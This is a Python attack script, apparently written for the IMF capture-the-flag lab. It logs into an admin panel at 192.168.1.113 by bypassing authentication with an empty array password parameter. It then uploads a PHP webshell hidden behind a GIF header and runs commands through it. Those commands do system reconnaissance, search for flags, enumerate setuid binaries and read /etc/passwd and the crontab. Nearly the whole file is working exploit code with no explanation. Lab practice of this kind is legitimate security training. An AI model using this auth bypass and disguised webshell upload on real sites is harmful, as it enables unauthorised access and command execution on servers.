#!/usr/bin/env python3
"""IMF CTF - Webshell command execution"""
import requests, re, sys

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'

# Upload shell 
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('cmd.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_hash = m.group(1)
shell_url = f'http://192.168.1.113/imfadministrator/uploads/{shell_hash}.gif'
print(f"Shell URL: {shell_url}")

def cmd(command):
    """Execute command via webshell"""
    r = s.get(shell_url, params={'1': command})
    # The response starts with GIF binary header, then command output
    # Find where the GIF data ends and command output begins
    content = r.content
    # GIF ends with 0x3b (;) then the PHP output follows
    gif_end = content.find(b'\x00;')
    if gif_end != -1:
        output = content[gif_end+2:].decode('utf-8', errors='replace').strip()
    else:
        # Try to find output after the GIF header
        output = content[len(gif_header):].decode('utf-8', errors='replace').strip()
    return output

# Basic recon
print(f"\n=== id ===\n{cmd('id')}")
print(f"\n=== whoami ===\n{cmd('whoami')}")
print(f"\n=== pwd ===\n{cmd('pwd')}")
print(f"\n=== uname -a ===\n{cmd('uname -a')}")

# Find flags
print(f"\n=== Find flag files ===\n{cmd('find / -name flag* -type f 2>/dev/null')}")
print(f"\n=== ls upload dir ===\n{cmd('ls -la /var/www/html/imfadministrator/uploads/')}")
print(f"\n=== Check for flag5 ===\n{cmd('grep -r flag5 /var/www/html/ 2>/dev/null | head -20')}")
print(f"\n=== /var/www/html contents ===\n{cmd('find /var/www/html -name flag* 2>/dev/null')}")
print(f"\n=== Check for setuid binaries ===\n{cmd('find / -perm -4000 -type f 2>/dev/null')}")
print(f"\n=== Read /etc/passwd ===\n{cmd('cat /etc/passwd')}")
print(f"\n=== Crontab ===\n{cmd('cat /etc/crontab')}")
print(f"\n=== Home directories ===\n{cmd('ls -la /home/')}")

# Check for flag5 in various locations
print(f"\n=== Search flag text ===")
print(cmd('grep -r "flag5" /var/www/ 2>/dev/null'))
print(cmd('grep -r "flag5" /etc/ 2>/dev/null | head -5'))
print(cmd('grep -r "flag5" /tmp/ 2>/dev/null'))
print(cmd('grep -r "flag5" /root/ 2>/dev/null'))
